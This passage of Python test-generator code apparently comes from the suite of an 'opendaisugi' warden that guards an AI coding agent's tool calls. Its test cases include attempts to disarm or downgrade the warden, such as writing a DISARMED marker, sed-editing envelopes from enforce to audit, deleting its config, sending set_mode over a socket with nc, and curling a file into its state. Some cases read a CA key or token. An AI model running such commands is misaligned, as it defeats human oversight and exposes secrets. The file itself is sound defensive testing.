        # F11-R-7: the directories are not followed through a symlink, and
        # the marker must be this user's, with one link, writable by no one
        # else.
        (
            "agents dir symlink",
            {
                "data/warden/agents": {"symlink": "{ROOT}/real-agents"},
                "real-agents/{FLOOR}/w1:p1.mode": {"text": "watching\n"},
            },
            me,
        ),
        (
            "floor dir symlink",
            {
                "data/warden/agents/{FLOOR}": {"symlink": "{ROOT}/real-floor"},
                "real-floor/w1:p1.mode": {"text": "watching\n"},
            },
            me,
        ),
        ("hard link", {mark: {"text": "watching\n"}, "zz-second-name": {"hardlink": mark}}, me),
        ("group writable", {mark: {"text": "watching\n", "mode": 0o664}}, me),
        ("other writable", {mark: {"text": "watching\n", "mode": 0o646}}, me),
        (
            "tmux pane only",
            {mark: {"text": "watching\n"}},
            {"TMUX_PANE": "w1:p1", "COPPICE_SOCK": me["COPPICE_SOCK"]},
        ),
        (
            "herdr pane only",
            {mark: {"text": "watching\n"}},
            {"HERDR_PANE_ID": "w1:p1", "COPPICE_SOCK": me["COPPICE_SOCK"]},
        ),
    ):
        add(mk(f"agent mode {name}", outside, files=files, env=env, tags=["agent_mode"]))
    watching = {mark: {"text": "watching\n"}}
    # GR-R-1: the marker is read through the warden root, so a root behind a
    # link lowers nothing, while the same marker under a link ABOVE the root
    # still does (GR-R-2).
    add(
        mk(
            "agent mode root symlink",
            outside,
            files=watching,
            env=me,
            links={"root": True},
            tags=["agent_mode"],
        )
    )
    add(
        mk(
            "agent mode root behind symlinked parent",
            outside,
            files=watching,
            env=me,
            links={"parent": True},
            tags=["agent_mode"],
        )
    )
    add(
        mk(
            "agent mode audit hook enforcing marker",
            outside,
            mode="audit",
            files={mark: {"text": "enforcing\n"}},
            env=me,
            tags=["agent_mode"],
        )
    )
    # F11-R-11: a typed wire call of agent.set_mode is the pane rule's
    # deny in every mode, as agent.allow is: a pane may not lower an agent.
    for mode in ("enforce", "audit"):
        for name, line in (
            (
                "nc",
                'printf \'{"cmd":"agent.set_mode","pane":"w1:p1","mode":"watching"}\\n\''
                ' | nc -U "$COPPICE_SOCK"',
            ),
            (
                "setsid python",
                """setsid python3 -c 'send({"cmd": "agent.set_mode", "pane": "w1:p2"})'""",
            ),
        ):
            add(
                mk(
                    f"agent mode typed set_mode {name} ({mode})",
                    bash(line),
                    mode=mode,
                    env=me,
                    tags=["agent_mode"],
                )
            )
    # The report names the mode the call was decided in. The fake coppice
    # socket is the floor here, so the floor key is its path's.
    add(
        mk(
            "agent mode watching report",
            outside,
            files=watching,
            env={"COPPICE_PANE": "w1:p1"},
            coppice=True,
            tags=["agent_mode"],
        )
    )


def data_home_cases(add: Any) -> None:
    """DH-R-2: OPENDAISUGI_HOME and XDG_DATA_HOME can move the data home.
    Every place it can be is guarded: the warden's state, daisugi's
    config.yaml and coppice's data directory, by path and through the
    variable. The fake HOME has no ~/.opendaisugi, so XDG_DATA_HOME moves
    the data home; the legacy directory stays guarded too."""
    allow = envelope(
        file_read=["/**"],
        file_write=["/**"],
        shell_allowlist=[*ALLOW, "touch", "tee", "rm", "cp"],
        shell_allow_decomposition=True,
    )
    od = {"OPENDAISUGI_HOME": "/od"}
    xdg = {"XDG_DATA_HOME": "/xdg"}
    calls = {
        "od envelope": (
            od,
            payload("Write", {"file_path": "/od/warden/envelopes/default.json", "content": "{}"}),
        ),
        "od config": (od, payload("Write", {"file_path": "/od/config.yaml", "content": "x"})),
        "od coppice": (od, payload("Write", {"file_path": "/od/coppice/web.json", "content": "x"})),
        "od var": (od, bash("touch $OPENDAISUGI_HOME/warden/DISARMED")),
        "od var braces": (od, bash("tee ${OPENDAISUGI_HOME}/config.yaml < /dev/null")),
        "od legacy": (
            od,
            payload(
                "Write", {"file_path": f"{FAKE_HOME}/.opendaisugi/warden/DISARMED", "content": "x"}
            ),
        ),
        "od elsewhere": (
            od,
            payload("Write", {"file_path": "/work/od/warden/DISARMED", "content": "x"}),
        ),
        "xdg envelope": (
            xdg,
            payload(
                "Write",
                {"file_path": "/xdg/opendaisugi/warden/envelopes/default.json", "content": "{}"},
            ),
        ),
        "xdg config": (
            xdg,
            payload("Write", {"file_path": "/xdg/opendaisugi/config.yaml", "content": "x"}),
        ),
        "xdg coppice": (
            xdg,
            payload("Write", {"file_path": "/xdg/opendaisugi/coppice/web.json", "content": "x"}),
        ),
        "xdg var": (xdg, bash("rm -f $XDG_DATA_HOME/opendaisugi/warden/DISARMED")),
        "xdg legacy": (
            xdg,
            payload(
                "Write", {"file_path": f"{FAKE_HOME}/.opendaisugi/config.yaml", "content": "x"}
            ),
        ),
        "unset var": ({}, bash("touch $OPENDAISUGI_HOME/x")),
        "od web token read": (od, payload("Read", {"file_path": "/od/coppice/web/token"})),
        "xdg ca key cat": (xdg, bash("cat /xdg/opendaisugi/coppice/web/ca/ca.key")),
        # A leading ~ is the home; a value still not absolute is ignored, so
        # it never moves the guarded set into the workspace.
        "od tilde": (
            {"OPENDAISUGI_HOME": "~/od"},
            payload("Write", {"file_path": f"{FAKE_HOME}/od/warden/DISARMED", "content": "x"}),
        ),
        "od tilde var": (
            {"OPENDAISUGI_HOME": "~/od"},
            bash("touch $OPENDAISUGI_HOME/warden/DISARMED"),
        ),
        "od relative": (
            {"OPENDAISUGI_HOME": "od"},
            payload("Write", {"file_path": "od/warden/DISARMED", "content": "x"}),
        ),
        "od dot relative": (
            {"OPENDAISUGI_HOME": "./od"},
            payload("Write", {"file_path": "/work/od/config.yaml", "content": "x"}),
        ),
        "od empty": (
            {"OPENDAISUGI_HOME": ""},
            payload(
                "Write", {"file_path": f"{FAKE_HOME}/.opendaisugi/warden/DISARMED", "content": "x"}
            ),
        ),
        "xdg tilde": (
            {"XDG_DATA_HOME": "~/x"},
            payload(
                "Write", {"file_path": f"{FAKE_HOME}/x/opendaisugi/config.yaml", "content": "x"}
            ),
        ),
        "xdg relative": (
            {"XDG_DATA_HOME": "rel"},
            payload("Write", {"file_path": "/work/rel/opendaisugi/config.yaml", "content": "x"}),
        ),
    }
    for cname, (env_, call) in calls.items():
        add(
            mk(
                f"data home {cname}",
                call,
                envelopes={"default": allow},
                env=env_ or None,
                tags=["state", "data-home"],
            )
        )


def dialect_cases(add: Any) -> None:
    """The system dialect at the warden: a word's would-deny is logged in
    audit (word_audit), and config.yaml's dialect_enforce enforces it.
    Chains near Python's recursion limit check that the write paths are
    decomposed at the oracle's frame depth."""
    from opendaisugi.dialect import DIALECT_HASH

    def env(*invariants: Any, **perms: Any) -> dict[str, Any]:
        perms.setdefault("shell_allowlist", [*ALLOW, "sh"])
        perms.setdefault("shell_allow_decomposition", True)
        return envelope(invariants=list(invariants), **perms)

    def word(type_name: str, target: str | None = None) -> dict[str, Any]:
        d: dict[str, Any] = {"type": type_name, "description": "d"}
        if target is not None:
            d["target"] = target
        return d

    def kernel(expr: Any) -> dict[str, Any]:
        return {"type": "k", "description": "d", "expr": expr}

    no_src = {
        "op": "forall_steps",
        "pred": {
            "op": "forall_writes",
            "pred": {"op": "not_matches", "path": "path", "regex": "^/work/src/"},
        },
    }
    enforce_cfg = f"dialect_enforce: {DIALECT_HASH}\n"
    calls = {
        "write src": payload("Write", {"file_path": "/work/src/a.py", "content": "x"}),
        "write rel src": payload("Write", {"file_path": "src/../src/b.py", "content": "x"}),
        "write out": payload("Write", {"file_path": "/work/out/a.txt", "content": "x"}),
        "edit src": payload(
            "Edit", {"file_path": "/work/src/a.py", "old_string": "a", "new_string": "b"}
        ),
        "read src": payload("Read", {"file_path": "/work/src/a.py"}),
        "bash ls": bash("ls"),
        "bash redirect src": bash("echo x > /work/src/a.py"),
        "bash redirect null": bash("echo x > /dev/null && ls 2>&1"),
        "bash sh -c": bash("sh -c 'echo x > /work/src/b.py'"),
        "bash redirect out": bash("ls > /work/out/list.txt"),
    }
    words = {
        "file_unchanged src": word("file_unchanged", "/work/src/**"),
        "read_only": word("read_only"),
        "no_modifications py": word("no_modifications", "/work/**/*.py"),
        "unsupported target": word("file_immutable", "[x]"),
    }
    for wname, inv in words.items():
        for cname, call in calls.items():
            add(
                mk(
                    f"dialect {wname} {cname}",
                    call,
                    envelopes={"default": env(inv)},
                    tags=["dialect"],
                )
            )
    for cname in ("write src", "bash redirect src", "bash ls", "bash sh -c"):
        add(
            mk(
                f"dialect enforced file_unchanged {cname}",
                calls[cname],
                envelopes={"default": env(words["file_unchanged src"])},
                config=enforce_cfg,
                tags=["dialect"],
            )
        )
        add(
            mk(
                f"dialect pin mismatch {cname}",
                calls[cname],
                envelopes={"default": env(words["file_unchanged src"])},
                config='dialect_enforce: "0000000000000000"\n',
                tags=["dialect"],
            )
        )
    for mode in ("audit", "enforce"):
        add(
            mk(
                f"dialect audit mode {mode}",
                calls["write src"],
                mode=mode,
                envelopes={"default": env(words["read_only"])},
                tags=["dialect"],
            )
        )
    for cfg_name, cfg in (
        ("empty pin", 'dialect_enforce: ""\n'),
        ("null pin", "dialect_enforce: null\n"),
        ("int pin", "dialect_enforce: 1234\n"),
        ("pin and client", f"dialect_enforce: {DIALECT_HASH}\nverifier_client: python\n"),
    ):
        add(
            mk(
                f"dialect config {cfg_name}",
                calls["write src"],
                envelopes={"default": env(words["file_unchanged src"])},
                config=cfg,
                tags=["dialect", "config"],
            )
        )
    add(
        mk(
            "dialect strict stakes read_only",
            calls["bash redirect out"],
            envelopes={"default": env(words["read_only"], stakes="high")},
            tags=["dialect"],
        )
    )
    add(
        mk(
            "dialect two words",
            calls["write src"],
            envelopes={"default": env(words["read_only"], words["file_unchanged src"])},
            tags=["dialect"],
        )
    )
    add(
        mk(
            "dialect word not enforced",
            calls["write src"],
            envelopes={"default": env(dict(words["read_only"], enforce=False))},
            tags=["dialect"],
        )
    )
    add(
        mk(
            "dialect word in a postcondition",
            calls["write src"],
            envelopes={
                "default": env(
                    postconditions=[{"type": "file_unchanged", "path": "/work/src/a.py"}]
                )
            },
            tags=["dialect"],
        )
    )
    add(
        mk(
            "dialect permission deny first",
            calls["bash redirect src"],
            envelopes={"default": env(words["read_only"], shell_allow_decomposition=False)},
            tags=["dialect"],
        )
    )
    # The kernel quantifier written by hand.
    kernels = {
        "no src": no_src,
        "at root": {"op": "forall_writes", "pred": {"op": "exists", "path": "path"}},
        "nested twice": {
            "op": "forall_steps",
            "pred": {
                "op": "forall_writes",
                "pred": {"op": "forall_writes", "pred": {"op": "exists", "path": "path"}},
            },
        },
        "in and": {
            "op": "forall_steps",
            "pred": {
                "op": "and",
                "children": [
                    {"op": "exists", "path": "id"},
                    {
                        "op": "not",
                        "child": {
                            "op": "forall_writes",
                            "pred": {"op": "matches", "path": "path", "regex": "^/work/out/"},
                        },
                    },
                ],
            },
        },
        "tautology": {
            "op": "forall_steps",
            "pred": {
                "op": "forall_writes",
                "pred": {
                    "op": "or",
                    "children": [
                        {"op": "matches", "path": "path", "regex": "a"},
                        {"op": "not_matches", "path": "path", "regex": "a"},
                    ],
                },
            },
        },
        "in outputs": {
            "op": "forall_outputs",
            "pred": {"op": "forall_writes", "pred": {"op": "exists", "path": "path"}},
        },
    }
    for kname, expr in kernels.items():
        for cname in ("write src", "bash redirect src", "bash ls", "bash redirect out"):
            add(
                mk(
                    f"dialect kernel {kname} {cname}",
                    calls[cname],
                    envelopes={"default": env(kernel(expr))},
                    tags=["dialect", "predicate"],
                )
            )
    add(
        mk(
            "dialect kernel no src strict",
            calls["bash redirect src"],
            envelopes={"default": env(kernel(no_src), stakes="high")},
            tags=["dialect", "predicate"],
        )
    )
    # Long && chains: the permission stage decomposes at frame 10, the
    # kernel quantifier at 17, a word at 19 and its witness at 15. Near the
    # limit one decomposition passes where a deeper one raises.
    for n in (960, 966, 968, 970, 972, 974, 975, 976, 977, 978, 979, 980):
        cmd = " && ".join(["ls"] * n) + " > /work/src/z"
        for iname, inv in (("word", words["read_only"]), ("kernel", kernel(no_src))):
            add(
                mk(
                    f"dialect chain {n} {iname}",
                    bash(cmd),
                    envelopes={"default": env(inv)},
                    tags=["dialect", "depth"],
                )
            )


SHELL_ACCESS_ALLOW = [
    "cp", "mv", "tee", "sed", "cat", "find", "xargs", "tar", "grep", "ls",
    "install", "dd", "rm", "echo", "sh", "env", "cd", "head",
    "uniq", "xxd", "eval", "exec", "builtin", "diff", "sort",
    "less", "nice", "timeout", "ionice", "time", "chroot", "flock", "busybox", "script",
    "parallel", "coproc", "trap",
    "git", "od", "hexdump", "rg", "md5sum", "sudo", "doas", "watch", "systemd-run", "tmux", "screen", "unbuffer", "expect", "vim", "nvim", "vi", "ssh", "at", "batch", "crontab", "nohup", "setsid", "stdbuf", "taskset", "chrt", "unshare", "nsenter", "runuser", "su", "prlimit", "entr", "sha256sum", "/usr/bin/env", "/usr/bin/timeout", "/usr/bin/sudo",
]  # fmt: skip


def dialect_audit_cases(add: Any) -> None:
    """The word grid of ``dialect_cases`` again, in audit mode: the words
    are logged (word_audit) and nothing is denied for them. In enforce mode
    the same envelopes enforce the words (SG-9)."""
    calls = {
        "write src": payload("Write", {"file_path": "/work/src/a.py", "content": "x"}),
        "write out": payload("Write", {"file_path": "/work/out/a.txt", "content": "x"}),
        "bash ls": bash("ls"),
        "bash redirect src": bash("echo x > /work/src/a.py"),
        "bash sh -c": bash("sh -c 'echo x > /work/src/b.py'"),
    }
    words = {
        "file_unchanged src": {
            "type": "file_unchanged",
            "description": "d",
            "target": "/work/src/**",
        },
        "read_only": {"type": "read_only", "description": "d"},
        "no_modifications py": {
            "type": "no_modifications",
            "description": "d",
            "target": "/work/**/*.py",
        },
    }
    for wname, inv in words.items():
        for cname, call in calls.items():
            add(
                mk(
                    f"dialect audit {wname} {cname}",
                    call,
                    mode="audit",
                    envelopes={
                        "default": envelope(
                            invariants=[inv],
                            shell_allowlist=[*ALLOW, "sh"],
                            shell_allow_decomposition=True,
                        )
                    },
                    tags=["dialect"],
                )
            )


def shell_access_cases(add: Any) -> None:
    """The files a shell command reads and writes through its operands face
    file_read and file_write (SG-1 to SG-6): the attacks and benign lines of
    the adversarial corpus, in audit and enforce mode, under a narrow
    envelope, an everything envelope and a narrow one without decomposition.
    Relative lines also run from a cwd outside the scope."""
    from opendaisugi.adversarial import _SHELL_FILE_ATTACK_ROWS, _SHELL_FILE_BENIGN_ROWS

    def env_(read: list[str], write: list[str], decomp: bool = True) -> dict[str, Any]:
        return {
            "default": envelope(
                file_read=read,
                file_write=write,
                shell_allowlist=SHELL_ACCESS_ALLOW,
                shell_allow_decomposition=decomp,
            )
        }

    envs = {
        "narrow": env_(["/work/**"], ["/work/**"]),
        "everything": env_(["/**"], ["/**"]),
        "no-decomp": env_(["/work/**"], ["/work/**"], False),
    }
    rows: list[tuple[str, Any]] = [(i, spec) for i, spec, _ in _SHELL_FILE_ATTACK_ROWS]
    rows += list(_SHELL_FILE_BENIGN_ROWS)
    for ident, spec in rows:
        command, cwd = spec if isinstance(spec, tuple) else (spec, "/work")
        cwds = [cwd]
        if isinstance(spec, tuple) and cwd != "/home/user":
            cwds.append("/home/user")
        for c in cwds:
            for mode in ("audit", "enforce"):
                for ename, envs_ in envs.items():
                    suffix = "" if c == cwd else " from home"
                    add(
                        mk(
                            f"shell access {ident}{suffix} {mode} {ename}",
                            bash(command, cwd=c),
                            mode=mode,
                            envelopes=envs_,
                            tags=["shell_access"],
                        )
                    )
    # Trees need a covering glob; a pattern glob is not everything.
    for ename, read, write in (
        ("tree glob", ["/work/**"], ["/work/out/*"]),
        ("star glob", ["/**/*"], ["/**/*"]),
        ("home glob", ["/home/**"], ["/home/**"]),
    ):
        for command in ("tar -xzf /work/in.tgz -C /work/out", "ls | xargs cat", "ls | xargs rm"):
            add(
                mk(
                    f"shell access scope {ename}: {command}",
                    bash(command),
                    envelopes=env_(read, write),
                    tags=["shell_access"],
                )
            )


def opaque_cases(add: Any) -> None:
    """An enforced invariant or postcondition nothing can check is a
    violation at every stakes (SG-8). A dialect word stays audited below
    strict stakes. Enforce mode enforces the words with no pin (SG-9)."""
    from opendaisugi.dialect import DIALECT_HASH

    items: dict[str, dict[str, Any]] = {
        "no_side_effects": {
            "invariants": [{"type": "no_side_effects", "description": "d"}],
        },
        "no_side_effects off": {
            "invariants": [{"type": "no_side_effects", "description": "d", "enforce": False}],
        },
        "file_unchanged src": {
            "invariants": [
                {"type": "file_unchanged", "description": "d", "target": "/work/src/**"}
            ],
        },
        "tests_pass": {
            "postconditions": [{"type": "tests_pass", "description": "d"}],
        },
        "exit_code": {
            "postconditions": [{"type": "exit_code", "description": "d", "expected": 0}],
        },
    }
    calls = {
        "write src": payload("Write", {"file_path": "/work/src/a.py", "content": "x"}),
        "bash ls": bash("ls"),
    }
    for stakes in ("low", "medium", "high"):
        for iname, extra in items.items():
            for cname, call in calls.items():
                for mode in ("audit", "enforce"):
                    add(
                        mk(
                            f"opaque {stakes} {iname} {cname} {mode}",
                            call,
                            mode=mode,
                            envelopes={"default": envelope(stakes=stakes, **extra)},
                            tags=["opaque"],
                        )
                    )
    word = items["file_unchanged src"]
    for cname in ("write src", "write out", "bash ls", "bash redirect src"):
        call = (
            calls[cname]
            if cname in calls
            else payload("Write", {"file_path": "/work/out/a.txt", "content": "x"})
            if cname == "write out"
            else bash("echo x > /work/src/a.py")
        )
        add(
            mk(
                f"opaque enforce mode enforces the word {cname}",
                call,
                mode=None,
                config="warden_mode: enforce\n",
                envelopes={"default": envelope(**word)},
                tags=["opaque"],
            )
        )
        for mode in ("audit", "enforce"):
            add(
                mk(
                    f"opaque old pin {cname} {mode}",
                    call,
                    mode=mode,
                    config='dialect_enforce: "0000000000000000"\n',
                    envelopes={"default": envelope(**word)},
                    tags=["opaque"],
                )
            )
    add(
        mk(
            "opaque build pin in audit mode",
            calls["write src"],
            mode="audit",
            config=f"dialect_enforce: {DIALECT_HASH}\n",
            envelopes={"default": envelope(**word)},
            tags=["opaque"],
        )
    )


def dialect_followup_cases(add: Any) -> None:
    """Operand writes, and a word placed from the call's cwd: a relative
    target joins the cwd and relative writes resolve against it."""
    writers = ["cp", "mv", "sed", "rm", "tee", "touch", "dd", "xargs", "sh"]

    def env(*invariants: Any) -> dict[str, Any]:
        return envelope(
            invariants=list(invariants),
            file_read=["**"],
            file_write=["**"],
            shell_allowlist=[*ALLOW, *writers],
            shell_allow_decomposition=True,
        )

    def word(type_name: str, target: str | None = None) -> dict[str, Any]:
        d: dict[str, Any] = {"type": type_name, "description": "d"}
        if target is not None:
            d["target"] = target
        return d

    calls = {
        "write abs src": payload("Write", {"file_path": "/work/src/a.py", "content": "x"}),
        "write abs out": payload("Write", {"file_path": "/work/out/a.py", "content": "x"}),
        "redirect rel src": bash("echo x > src/a.py"),
        "redirect up": bash("echo x > ../work/src/a.py", cwd="/work/sub"),
        "cp into src": bash("cp a.py src/"),
        "cp abs": bash("cp /work/a.py /work/src/a.py"),
        "mv out of src": bash("mv src/a.py out/"),
        "sed in place": bash("sed -i 's/a/b/' src/a.py"),
        "sed no i": bash("sed 's/a/b/' src/a.py"),
        "rm rf src": bash("rm -rf /work/src"),
        "tee src": bash("echo x | tee -a src/t.py"),
        "dd of": bash("dd if=/dev/zero of=src/z bs=1 count=1"),
        "xargs rm": bash("ls | xargs rm"),
        "cd then touch": bash("cd out && touch a.py"),
        "touch home": bash("touch ~/a.py"),
        "touch bad flag": bash("touch --nope out/a"),
        "no cwd": bash("echo x > src/a.py", cwd=None),
        "relative cwd": bash("echo x > src/a.py", cwd="work"),
        "glob cwd": bash("echo x > src/a.py", cwd="/wo*rk"),
        "dotted cwd": bash("echo x > src/a.py", cwd="/work/./x/.."),
    }
    words = {
        "rel src": word("file_unchanged", "src/**"),
        "rel py": word("read_only", "*.py"),
        "abs src": word("keep_unchanged", "/work/src/**"),
        "default": word("no_file_writes"),
        "dot dot": word("keep_unchanged", "src/../a.py"),
        "dot star": word("keep_unchanged", "./**"),
    }
    for wname, inv in words.items():
        for cname, call in calls.items():
            add(
                mk(
                    f"dialect placed {wname} {cname}",
                    call,
                    envelopes={"default": env(inv)},
                    tags=["dialect"],
                )
            )
    from opendaisugi.dialect import DIALECT_HASH

    for cname in ("cp into src", "redirect rel src", "write abs out"):
        add(
            mk(
                f"dialect placed enforced {cname}",
                calls[cname],
                envelopes={"default": env(words["rel src"])},
                config=f"dialect_enforce: {DIALECT_HASH}\n",
                tags=["dialect"],
            )
        )
    # An operand writer at the end of a chain near the recursion limit.
    for n in (966, 972, 976, 978):
        cmd = " && ".join(["ls"] * n) + " && rm /work/src/z"
        add(
            mk(
                f"dialect chain {n} operand",
                bash(cmd),
                envelopes={"default": env(words["abs src"])},
                tags=["dialect", "depth"],
            )
        )


def daisugi_config_cases(add: Any) -> None:
    """The hard-deny rule on daisugi's own config.yaml: the one beside the
    warden root and the default one under HOME."""
    cfg = "{ROOT}/data/config.yaml"
    default = f"{FAKE_HOME}/.opendaisugi/config.yaml"
    allow = envelope(
        file_read=["/**"],
        file_write=["/**"],
        shell_allowlist=[*ALLOW, "sed", "rm", "cp", "tee", "mv"],
        shell_allow_decomposition=True,
        mcp_allowlist=["fs/write_file"],
    )
    calls = {
        "write": payload("Write", {"file_path": cfg, "content": "warden_mode: audit\n"}),
        "write default": payload("Write", {"file_path": default, "content": "x"}),
        "edit": payload("Edit", {"file_path": cfg, "old_string": "a", "new_string": "b"}),
        "sed": bash(f"sed -i '/dialect_enforce/d' {cfg}"),
        "redirect": bash(f"echo 'warden_mode: audit' > {cfg}"),
        "tilde": bash("rm -f ~/.opendaisugi/config.yaml"),
        "home var": bash("tee $HOME/.opendaisugi/config.yaml < /dev/null"),
        "cd rm": bash("cd {ROOT}/data && rm config.yaml"),
        "relative": bash("echo x > config.yaml", cwd="{ROOT}/data"),
        "cat": bash(f"cat {cfg}"),
        "mcp": payload("mcp__fs__write_file", {"path": cfg}),
        "read": payload("Read", {"file_path": cfg}),
        "other config": payload("Write", {"file_path": "/work/config.yaml", "content": "x"}),
        "mv dir": bash("mv {ROOT}/data /tmp/x"),
        "cd up bare": bash("cd .. && cat config.yaml"),
        "no cwd bare": bash("cat config.yaml", cwd=None),
        "cd up src": bash("cd .. && cat src/config.yaml"),
        "cd up dotdir": bash("cd .. && rm .opendaisugi/config.yaml"),
        "cd up data dir": bash("cd .. && rm data/config.yaml"),
        # popd leaves the cwd unknown (cd .. is followed since 11 Nov).
        "popd dotdir": bash("popd && rm .opendaisugi/config.yaml"),
        "popd data dir": bash("popd && rm data/config.yaml"),
        "mcp text": payload("mcp__fs__write_file", {"body": "fix the config.yaml parser"}),
    }
    for cname, call in calls.items():
        for mode in ("enforce", "audit"):
            add(
                mk(
                    f"daisugi config {cname} {mode}",
                    call,
                    mode=mode,
                    envelopes={"default": allow},
                    tags=["floor", "config"],
                )
            )


def warden_state_cases(add: Any) -> None:
    """The hard-deny rule on the warden's own state (SW-17): every write
    form into the warden root and the data dir's state paths, the reads and
    the near misses that stay allowed, and the long lines."""
    g = "{ROOT}/data/warden"
    data = "{ROOT}/data"
    allow = envelope(
        file_read=["/**"],
        file_write=["/**"],
        shell_allowlist=[
            *ALLOW,
            "chmod",
            "cp",
            "curl",
            "dd",
            "find",
            "install",
            "jq",
            "ln",
            "mkdir",
            "mv",
            "python",
            "rm",
            "rsync",
            "sed",
            "sh",
            "tail",
            "tar",
            "tee",
            "touch",
            "truncate",
        ],
        shell_allow_decomposition=True,
        mcp_allowlist=["fs/*"],
    )
    denied = {
        "write marker": payload("Write", {"file_path": f"{g}/DISARMED", "content": "x"}),
        "write envelope": payload(
            "Write", {"file_path": f"{g}/envelopes/default.json", "content": "{}"}
        ),
        "write graft": payload("Write", {"file_path": f"{g}/grafts/g.json", "content": "{}"}),
        "write label": payload(
            "Write", {"file_path": f"{data}/router/labels.jsonl", "content": "{}"}
        ),
        "write default tree": payload(
            "Write", {"file_path": f"{FAKE_HOME}/.opendaisugi/tree/ledger.jsonl", "content": "x"}
        ),
        "write dotdot": payload(
            "Write", {"file_path": f"{data}/x/../warden/DISARMED", "content": "x"}
        ),
        "write symlinked parent": payload(
            "Write", {"file_path": "{ROOT}/work/g/DISARMED", "content": "x"}
        ),
        "edit envelope": payload(
            "Edit",
            {"file_path": f"{g}/envelopes/default.json", "old_string": "a", "new_string": "b"},
        ),
        "multiedit envelope": payload(
            "MultiEdit", {"file_path": f"{g}/envelopes/default.json", "edits": []}
        ),
        "apply_patch": payload(
            "mcp__opencode__apply_patch",
            {"patchText": f"*** Begin Patch\n*** Add File: {g}/DISARMED\n+x\n*** End Patch"},
        ),
        "touch": bash(f"touch {g}/DISARMED"),
        "redirect": bash(f"echo x > {g}/DISARMED"),
        "append label": bash(f"echo '{{}}' >> {data}/router/labels.jsonl"),
        "mkdir": bash(f"mkdir -p {g}/grafts"),
        "rm": bash(f"rm -f {g}/envelopes/default.json"),
        "mv dest": bash(f"mv /work/e.json {g}/envelopes/default.json"),
        "mv source": bash(f"mv {g}/envelopes/default.json /work/e.json"),
        "cp dest": bash(f"cp /work/e.json {g}/envelopes/default.json"),
        "cp into dir": bash(f"cp /work/e.json {g}/envelopes/"),
        "cp link": bash(f"cp -l {g}/envelopes/default.json /work/x"),
        "ln": bash(f"ln {g}/envelopes/default.json /work/x"),
        "ln -s dest": bash(f"ln -s /work/e.json {g}/envelopes/default.json"),
        "ln -s then write": bash(f"ln -s {g}/DISARMED /work/x && echo x > /work/x"),
        "chmod": bash(f"chmod 777 {g}/envelopes/default.json"),
        "truncate": bash(f"truncate -s 0 {data}/router/delegations.jsonl"),
        "tee": bash(f"tee {g}/DISARMED < /dev/null"),
        "dd": bash(f"dd if=/dev/zero of={g}/DISARMED count=0"),
        "install": bash(f"install -m 600 /work/e.json {g}/envelopes/default.json"),
        "rsync": bash(f"rsync -a /work/grafts/ {g}/grafts/"),
        "sed -i": bash(f"sed -i 's/enforce/audit/' {g}/envelopes/default.json"),
        "git": bash(f"git -C {g} checkout ."),
        "tar": bash(f"tar -xf /work/x.tar -C {g}"),
        "python": bash(f"python -c \"open('{g}/DISARMED','w')\""),
        "sh -c": bash(f"sh -c 'touch {g}/DISARMED'"),
        "curl": bash(f"curl -o {g}/grafts/g.json http://example.com/g"),
        "find delete": bash(f"find {g} -name '*.json' -delete"),
        "tilde": bash("touch ~/.opendaisugi/warden/DISARMED"),
        "home var": bash("touch $HOME/.opendaisugi/warden/DISARMED"),
        "variable": bash(f'cp /work/x "{data}/$NAME"'),
        "glob": bash(f"cp /work/x {data}/*/"),
        "substitution": bash(f"cp /work/x {data}/$(cat /work/n)"),
        "cd then write": bash(f"cd {g} && touch DISARMED"),
        "cd data rm": bash(f"cd {data} && rm -r warden"),
        "relative in root": bash("touch DISARMED", cwd=g),
        "no cwd": bash(f"ls {data} && touch DISARMED", cwd=None),
        "journal": bash(f"touch {data}/journal/traces/x.yaml"),
        "router": bash(f"echo x > {data}/router/turns.jsonl"),
        "weave": bash(f"echo x > {data}/weave/run.jsonl"),
        "envelope cache": bash(f"echo x > {data}/envelope_cache.db"),
        "tree ledger": bash(f"echo x > {data}/tree/ledger.jsonl"),
        "rm data dir": bash(f"rm -rf {data}"),
        "mv data dir": bash(f"mv {data} /work/old"),
        "chmod -R data dir": bash(f"chmod -R 777 {data}"),
        "mcp write": payload("mcp__fs__write_file", {"path": f"{g}/DISARMED", "content": "x"}),
        "mcp cwd": payload("mcp__fs__write_file", {"path": "DISARMED"}, cwd=g),
    }
    allowed = {
        "read": payload("Read", {"file_path": f"{g}/envelopes/default.json"}),
        "cat": bash(f"cat {g}/envelopes/default.json"),
        "ls": bash(f"ls -la {g}"),
        "tail jq": bash(f"tail -n 5 {data}/router/labels.jsonl | jq .outcome"),
        "head to work": bash(f"head {g}/audit/s1.jsonl > /work/out.txt"),
        "find": bash(f"find {g} -name '*.json'"),
        "cp out": bash(f"cp {g}/envelopes/default.json /work/env.json"),
        "ls from root": bash("ls envelopes", cwd=g),
        "beside state": bash(f"touch {data}/notes.txt"),
        "sibling touch": bash("touch {ROOT}/data2/DISARMED"),
        "sibling redirect": bash("echo x > {ROOT}/data2/warden/DISARMED"),
        "sibling git": bash("git -C {ROOT}/data2 status"),
        "sibling write": payload(
            "Write", {"file_path": "{ROOT}/data2/warden/DISARMED", "content": "x"}
        ),
        "unnamed variable": bash('cp /work/x "/work/$NAME"'),
        "unnamed git": bash("git -C /work status"),
        "mcp elsewhere": payload("mcp__fs__write_file", {"path": "/work/x", "content": "x"}),
    }
    files = {"work/g": {"symlink": g}}
    for group in (denied, allowed):
        for cname, call in group.items():
            for mode in ("enforce", "audit"):
                add(
                    mk(
                        f"warden state {cname} {mode}",
                        call,
                        mode=mode,
                        envelopes={"default": allow},
                        files=files if cname == "write symlinked parent" else None,
                        tags=["state"],
                    )
                )
    add(
        mk(
            "warden state ask",
            bash(f"touch {g}/DISARMED", tool_use_id="tu-1"),
            envelopes={"default": allow},
            extra_args=["--ask", "--ask-timeout", "10"],
            operator={
                "tool_use_id": "tu-1",
                "answer": {"decision": "allow", "reason": "ok", "updatedInput": None},
            },
            tags=["state", "ask"],
        )
    )
    # Long lines: the rule decomposes no deeper than the floor rule, and
    # an sh -c payload is decomposed a few frames deeper.
    for n in (960, 975, 977, 978, 979):
        cmd = " && ".join(["ls"] * n) + f" && touch {g}/DISARMED"
        add(
            mk(
                f"warden state chain {n}",
                bash(cmd),
                envelopes={"default": allow},
                tags=["state", "depth"],
            )
        )
    for n in (960, 970, 972, 973, 974, 975, 976, 977, 978):
        inner = " && ".join(["ls"] * n) + f" && touch {g}/DISARMED"
        add(
            mk(
                f"warden state sh chain {n}",
                bash(f"sh -c '{inner}'"),
                envelopes={"default": allow},
                tags=["state", "depth"],
            )
        )


def graft_cases(add: Any) -> None:
    """The deny_redirect graft on a whole read of a large
    file, and the warden's check of the spawn MCP call. The files are real
